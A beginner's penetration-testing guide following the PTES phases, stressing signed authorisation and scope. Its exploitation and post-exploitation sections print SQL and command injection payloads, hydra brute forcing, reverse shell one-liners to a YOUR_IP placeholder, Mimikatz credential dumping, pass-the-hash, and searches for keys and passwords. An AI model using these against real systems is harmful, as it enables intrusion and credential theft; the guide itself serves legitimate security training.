# 🔴 Penetration Testing Walkthrough — PTES
**Penetration Testing Execution Standard (PTES) — Beginner Field Guide**

> **What is PTES?**
> The Penetration Testing Execution Standard is a framework that defines what a real penetration test should consist of. It covers everything from initial communication with a client through to the final report. Use this guide every time you conduct an engagement.

---

## Overview — The 7 Phases of PTES

```
Phase 1 → Pre-Engagement
Phase 2 → Intelligence Gathering (OSINT & Recon)
Phase 3 → Threat Modelling
Phase 4 → Vulnerability Analysis
Phase 5 → Exploitation
Phase 6 → Post-Exploitation
Phase 7 → Reporting
```

Work through each phase in order. Do not skip phases — especially pre-engagement.

---

## PHASE 1 — Pre-Engagement

> **Goal:** Establish the legal and operational foundation before any testing begins. This phase protects you and the client.

---

### 1.1 Define the Scope

Before touching a single system, get the scope in writing. This defines exactly what you are and are not allowed to test.

**Questions to answer with the client:**
- Which IP addresses, domains, or applications are in scope?
- Are there any systems that must not be touched (production databases, payment processors)?
- What time windows are allowed for testing?
- Are social engineering and phishing in scope?
- Is physical access testing in scope?
- Are denial-of-service tests permitted?

**Checklist:**
- [ ] Written scope document signed by both parties
- [ ] IP ranges and/or domain names listed explicitly
- [ ] Out-of-scope items documented
- [ ] Testing hours agreed
- [ ] Emergency stop/contact procedure agreed

---

### 1.2 Rules of Engagement (RoE)

The RoE document governs how you conduct the test. It's separate from scope — it's about *how* you operate.

**What to define:**
- Who is your point of contact at the client? (Get their mobile number)
- What happens if you find a critical vulnerability mid-test?
- What happens if you accidentally cause an outage?
- Are you permitted to use destructive exploits?
- Can you retain data/credentials found during testing?

**Tip for beginners:** Always get a signed authorisation letter you can show to law enforcement if questioned. This is your "get out of jail" document.

---

### 1.3 Legal Agreements

**Documents you need before testing:**
- **Statement of Work (SoW)** — what you're doing and for how much
- **Non-Disclosure Agreement (NDA)** — protects client confidentiality
- **Authorisation Letter** — explicit written permission to test named systems
- **Rules of Engagement document** — operational conduct rules

**Never start testing without signed authorisation.** Testing without permission is a criminal offence in most jurisdictions regardless of intent.

---

### 1.4 Set Up Your Environment

**Before you begin:**
- [ ] Kali Linux (or your preferred distro) updated: `sudo apt update && sudo apt full-upgrade`
- [ ] VPN connected if testing remotely
- [ ] Note-taking tool open (CherryTree, Obsidian, or plain text)
- [ ] Screenshot tool ready (Flameshot on Linux: `flameshot gui`)
- [ ] Create a project folder structure:

```bash
mkdir -p ~/engagements/[CLIENT]-[DATE]/{recon,scans,exploits,evidence,loot,report}
cd ~/engagements/[CLIENT]-[DATE]
```

- [ ] Start logging everything: `script ~/engagements/[CLIENT]-[DATE]/terminal.log`

---

## PHASE 2 — Intelligence Gathering

> **Goal:** Learn as much as possible about the target *before* actively scanning. Good recon leads to better attacks. Bad recon wastes time.

---

### 2.1 Passive Reconnaissance (OSINT)

Passive recon means gathering information without directly touching the target systems. The target cannot detect this.

**Domain & DNS Information:**
```bash
# WHOIS lookup
whois target.com

# DNS records
dig target.com ANY
dnsx -d target.com -a -aaaa -mx -ns -txt

# Subdomain enumeration (passive)
subfinder -d target.com -o subdomains.txt
amass enum -passive -d target.com
```

**What to look for:**
- Subdomains (admin.target.com, dev.target.com, vpn.target.com)
- Mail servers (MX records — useful for phishing scope)
- IP addresses and hosting providers
- Technology stack hints from TXT records

---

**Google Dorking:**

Use Google to find information about the target that's publicly indexed.

```
# Find login pages
site:target.com inurl:login

# Find exposed files
site:target.com filetype:pdf OR filetype:xlsx OR filetype:docx

# Find subdomains
site:*.target.com

# Find error messages that reveal tech stack
site:target.com "powered by" OR "error" OR "exception"

# Find exposed admin panels
site:target.com inurl:admin OR inurl:dashboard OR inurl:wp-admin
```

---

**Certificate Transparency:**
```bash
# Find subdomains via SSL certificates
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq '.[].name_value' | sort -u
```

---

**Email Harvesting:**
```bash
# Find email addresses (useful for phishing engagements)
theHarvester -d target.com -b google,linkedin,bing -l 500
```

**What to record:**
- All discovered subdomains → `recon/subdomains.txt`
- IP addresses → `recon/ips.txt`
- Email addresses → `recon/emails.txt`
- Technology stack notes → `recon/tech-stack.md`
- Interesting URLs → `recon/urls.txt`

---

### 2.2 Active Reconnaissance

Active recon means directly probing the target. They *can* detect this. Only do this within agreed testing hours.

**Host Discovery:**
```bash
# Discover live hosts in a range
nmap -sn 192.168.1.0/24 -oN scans/host-discovery.txt

# If ICMP is blocked, try TCP ping
nmap -sn -PS22,80,443 192.168.1.0/24
```

**Port Scanning:**
```bash
# Quick scan — top 1000 ports
nmap -sV -sC -O 192.168.1.10 -oA scans/quick-scan

# Full port scan (all 65535 ports) — run this while doing other work
nmap -p- --min-rate 5000 192.168.1.10 -oA scans/full-scan

# Targeted scan on found ports
nmap -p 22,80,443,8080,8443 -sV -sC -A 192.168.1.10 -oA scans/targeted-scan
```

**Web Application Fingerprinting:**
```bash
# Identify technology stack
whatweb https://target.com
wappalyzer (browser extension)

# Check HTTP headers manually
curl -I https://target.com

# Directory and file enumeration
gobuster dir -u https://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt,js,asp,aspx -o scans/gobuster.txt

# Virtual host enumeration
gobuster vhost -u https://target.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

**What to record after recon:**
- Open ports and services → `scans/`
- Web application tech stack
- Interesting directories and files found
- Login portals discovered
- Version numbers of services

---

## PHASE 3 — Threat Modelling

> **Goal:** Think like the attacker. Based on what you've found, decide what attack paths are most likely to succeed and focus your effort there.

---

### 3.1 Identify Assets

List the high-value targets based on your recon:
- User databases
- Admin panels
- Payment systems
- Internal APIs
- File storage
- Active Directory / Domain Controllers

---

### 3.2 Identify Attack Vectors

For each asset, ask: *how could an attacker get to this?*

**Common attack paths for beginners to evaluate:**

| Attack Vector | Where to look |
|--------------|--------------|
| Web vulnerabilities | Login pages, search bars, file uploads, APIs |
| Authentication weaknesses | Default credentials, weak passwords, no MFA |
| Exposed services | Open ports with known CVEs |
| Misconfiguration | Open S3 buckets, directory listing, verbose errors |
| Outdated software | CMS versions, server versions, libraries |
| Social engineering | Phishing via emails found in recon |

---

### 3.3 Prioritise Your Attack Plan

Write down your top 5 attack paths to try, ordered by likelihood of success.

**Example priority list:**
```
1. Try default credentials on the admin panel at admin.target.com
2. Test the search functionality for SQL injection
3. Enumerate the /api/ directory for unauthenticated endpoints
4. Check for known CVEs on Apache Tomcat 9.0.43 (found on port 8080)
5. Test file upload functionality for unrestricted file upload
```

---

## PHASE 4 — Vulnerability Analysis

> **Goal:** Systematically find vulnerabilities. This is different from exploitation — you're *discovering* here, not yet *attacking*.

---

### 4.1 Automated Scanning

**Network vulnerability scanning:**
```bash
# Nessus (if available) or OpenVAS
# For quick automated scanning use:
nmap --script vuln 192.168.1.10 -oA scans/vuln-scan

# Nikto for web servers
nikto -h https://target.com -o scans/nikto.txt
```

**Web application scanning:**
```bash
# OWASP ZAP (GUI or CLI)
zap-baseline.py -t https://target.com -r scans/zap-report.html

# WPScan for WordPress sites
wpscan --url https://target.com --enumerate u,p,t --api-token [YOUR_TOKEN]
```

**Important:** Automated scanners produce false positives. *Every finding must be manually verified before it goes in your report.*

---

### 4.2 Manual Vulnerability Testing

**Web Application Checklist:**
- [ ] SQL Injection — test all input fields, URL parameters, headers
- [ ] XSS (Reflected, Stored, DOM) — test search, comments, profile fields
- [ ] Authentication — test for default credentials, username enumeration, lockout bypass
- [ ] Authorisation — test IDOR (can user A access user B's data?)
- [ ] File Upload — test for unrestricted upload, path traversal
- [ ] CSRF — check for missing anti-CSRF tokens on state-changing requests
- [ ] SSRF — test URL parameters that fetch remote content
- [ ] XXE — test XML input fields
- [ ] Insecure Direct Object References — change IDs in requests
- [ ] Security Headers — check for missing CSP, HSTS, X-Frame-Options

**Tools for manual web testing:**
```
Burp Suite — intercept and modify HTTP requests
Firefox DevTools — inspect requests, cookies, JavaScript
```

---

**Network / Infrastructure Checklist:**
- [ ] Default credentials on all services (SSH, FTP, Telnet, web UIs)
- [ ] Unpatched services with known CVEs (searchsploit [service] [version])
- [ ] SMB vulnerabilities (EternalBlue, null sessions)
- [ ] Anonymous FTP / file share access
- [ ] SNMP community strings
- [ ] SSL/TLS configuration weaknesses

```bash
# Check for known exploits
searchsploit apache 2.4.49

# Test SMB
enum4linux -a 192.168.1.10
smbclient -L //192.168.1.10 -N

# Check SSL/TLS
sslscan target.com
testssl.sh target.com
```

---

### 4.3 Document All Findings

For every potential vulnerability found, record:
```
Title:          [Descriptive name]
Location:       [URL, IP, port, parameter]
Evidence:       [Request/response, screenshot filename]
Severity guess: [Critical/High/Medium/Low/Info]
Status:         [To verify / Confirmed / False positive]
```

---

## PHASE 5 — Exploitation

> **Goal:** Prove that the vulnerabilities you found are real and exploitable. This is where you demonstrate actual impact.

**Important:** Only exploit what is in scope. Always use the least destructive exploit available to prove the point.

---

### 5.1 Exploitation Principles for Beginners

1. **Document everything before you exploit** — screenshot the pre-exploitation state
2. **Use the minimum payload needed** — don't run `rm -rf` to prove RCE; create a file instead
3. **Take notes in real time** — you will forget details if you wait
4. **Screenshot every step** — before, during, and after exploitation
5. **Don't clean up evidence** — leave artifacts for the client to verify (unless RoE says otherwise)

---

### 5.2 Common Exploitation Techniques

**SQL Injection:**
```bash
# Manual test
' OR '1'='1
' OR 1=1--
admin'--

# Automated extraction
sqlmap -u "https://target.com/login" --data="username=test&password=test" --dbs
sqlmap -u "https://target.com/login" --data="username=test&password=test" -D [dbname] --tables
sqlmap -u "https://target.com/login" --data="username=test&password=test" -D [dbname] -T [table] --dump
```

**Default Credentials:**
```bash
# Try common default credentials manually first
admin:admin, admin:password, admin:123456, root:root, admin:[blank]

# Automated (only if authorised for brute forcing)
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"
```

**Exploiting Known CVEs:**
```bash
# Find exploit
searchsploit [software] [version]

# Use Metasploit
msfconsole
search [cve or software name]
use [module number]
show options
set RHOSTS 192.168.1.10
set LHOST [your IP]
run
```

**Command Injection:**
```bash
# Test payloads (in web forms, URL parameters)
; whoami
| whoami
&& whoami
`whoami`
$(whoami)
```

---

### 5.3 Gaining a Shell

When exploitation results in code execution, establish a stable shell:

**Netcat listener (on your machine):**
```bash
nc -lvnp 4444
```

**Reverse shell payloads:**
```bash
# Bash
bash -i >& /dev/tcp/YOUR_IP/4444 0>&1

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("YOUR_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh"])'

# PowerShell (Windows)
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('YOUR_IP',4444);$stream = $client.GetStream();..."
```

**Upgrade to stable shell:**
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## PHASE 6 — Post-Exploitation

> **Goal:** Once you have access, determine the real impact. How far can you go? What can you access? This demonstrates the true business risk.

---

### 6.1 Situational Awareness

Immediately after gaining access, understand where you are:

```bash
# Who am I?
whoami && id

# What system is this?
uname -a
hostname
cat /etc/os-release

# What's on the network?
ip a
ip route
cat /etc/hosts

# What processes are running?
ps aux

# What other users exist?
cat /etc/passwd
```

---

### 6.2 Privilege Escalation

Can you escalate from a low-privileged user to root/SYSTEM?

**Linux privilege escalation:**
```bash
# Automated enumeration
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh && ./linpeas.sh | tee /tmp/linpeas-output.txt

# Check sudo permissions
sudo -l

# Check for SUID binaries
find / -perm -u=s -type f 2>/dev/null

# Check for writable cron jobs
cat /etc/crontab
ls -la /etc/cron*

# Check kernel version for known exploits
uname -r
searchsploit linux kernel [version]
```

**Windows privilege escalation:**
```powershell
# Automated enumeration
.\winPEAS.exe | Out-File C:\Temp\winpeas-output.txt

# Check current privileges
whoami /priv
whoami /groups

# Check for unquoted service paths, weak service permissions
sc query
accesschk.exe -uwcqv "Everyone" *
```

---

### 6.3 Lateral Movement

Can you move from your compromised host to other systems?

```bash
# Dump credentials (Mimikatz on Windows — requires SYSTEM or admin)
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

# Use found credentials to authenticate elsewhere
crackmapexec smb 192.168.1.0/24 -u administrator -p 'Password123'

# Pass the hash
crackmapexec smb 192.168.1.10 -u administrator -H [NTLM_HASH]
```

---

### 6.4 Data Identification (Proof of Impact)

Find sensitive data to prove impact — do *not* exfiltrate real customer data. Document that it exists.

```bash
# Find database config files
find / -name "*.conf" -o -name "*.config" -o -name "*.env" 2>/dev/null | grep -i db

# Search for credentials in files
grep -r "password" /var/www/ --include="*.php" --include="*.env" 2>/dev/null

# Find SSH keys
find / -name "id_rsa" 2>/dev/null
```

---

### 6.5 Persistence (If in Scope)

Demonstrating persistence shows the client what an attacker could maintain access with. Only do this if explicitly agreed in the RoE.

```bash
# Add a backdoor user (document — don't leave real backdoors)
# Create cron reverse shell entry
# Plant a web shell
```

---

### 6.6 Clean Up

At the end of testing, remove what you placed:
- [ ] Remove web shells
- [ ] Remove uploaded files
- [ ] Delete created user accounts
- [ ] Remove tools uploaded to target
- [ ] Document everything you changed in your notes

---

## PHASE 7 — Reporting

> **Goal:** Translate your technical findings into a professional document that the client can act on. This is the deliverable they paid for.

---

### 7.1 Organise Your Evidence

Before writing:
- [ ] All screenshots named descriptively (`finding-01-sqli-login-request.png`)
- [ ] All terminal logs saved
- [ ] All Burp Suite findings exported
- [ ] CVSS scores calculated for every finding
- [ ] Findings categorised by severity

---

### 7.2 Writing Your Report

Use your Pentest Report Tool and follow the Report Field Helper Guide (Guide 1) to fill in every section.

**Order of writing:**
1. Fill in engagement details first (quick)
2. Write your findings while the details are fresh
3. Write scope and methodology
4. Write executive summary last (you now know the full picture)

---

### 7.3 Quality Checklist Before Delivery

- [ ] No unexplained jargon in executive summary
- [ ] Every finding has a PoC or evidence
- [ ] Every finding has a remediation recommendation
- [ ] CVSS scores are accurate
- [ ] Severity ratings are consistent
- [ ] No copy-paste errors or [PLACEHOLDER] text left in
- [ ] Client name spelled correctly throughout
- [ ] Screenshots are legible and annotated
- [ ] Report reviewed by a second person if possible

---

## Quick Reference — Tools by Phase

| Phase | Tools |
|-------|-------|
| Recon (Passive) | theHarvester, Amass, subfinder, crt.sh, WHOIS, Google Dorks |
| Recon (Active) | Nmap, Gobuster, WhatWeb, Wappalyzer, Curl |
| Vuln Analysis | Nessus/OpenVAS, Nikto, Burp Suite, WPScan, SSLScan, Searchsploit |
| Exploitation | Metasploit, SQLMap, Hydra, Burp Suite, manual payloads |
| Post-Exploitation | LinPEAS, WinPEAS, Mimikatz, CrackMapExec, BloodHound |
| Reporting | Pentest Report Tool, CherryTree (notes), Flameshot (screenshots) |

---

## Phase Completion Checklist

Use this at the end of every engagement:

- [ ] Pre-engagement documents signed
- [ ] Recon completed and documented
- [ ] Threat model written
- [ ] All systems scanned
- [ ] All findings manually verified
- [ ] Exploitation documented with evidence
- [ ] Post-exploitation scope confirmed with client
- [ ] All changes to target systems reverted
- [ ] Report completed using Report Tool
- [ ] Report reviewed before delivery
- [ ] Findings delivered within agreed timeframe

---

*PTES Walkthrough Guide v1.0 — For beginner penetration testers*
*Reference: http://www.pentest-standard.org*
